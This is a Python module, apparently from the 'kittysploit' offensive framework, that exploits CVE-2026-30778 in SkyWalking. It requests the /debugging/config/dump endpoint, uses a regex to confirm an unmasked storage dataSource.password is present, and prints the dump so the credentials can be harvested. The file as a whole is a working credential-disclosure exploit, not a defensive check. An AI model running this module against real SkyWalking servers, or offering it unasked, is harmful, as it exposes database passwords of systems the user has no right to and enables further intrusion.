#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-30778 — SkyWalking storage password in config dump."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "SkyWalking CVE-2026-30778 password disclosure",
        "description": "Reads /debugging/config/dump for dataSource.password fields.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-30778"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-30778"],
        "tags": ["skywalking", "disclosure", "cve-2026-30778", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["credentials", "sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/skywalking_cve_2026_30778_detect"],
            },
        },
    }

    output_limit = OptInteger(4096, "Print limit", required=False, advanced=True)

    def run(self):
        r = self.http_request("GET", "/debugging/config/dump", allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("Config dump not available")
            return False
        body = r.text or ""
        if not re.search(
            r"storage[.][a-z0-9-]+[.]properties=[{][^}]*dataSource[.]password=[^*,}\s]",
            body,
        ):
            print_error("No dataSource.password in dump")
            return False
        lim = int(self.output_limit or 4096)
        print_success("SkyWalking dump contains storage password material")
        print_status(body if lim <= 0 else body[:lim])
        self.set_info(severity="high", cve="CVE-2026-30778")
        return True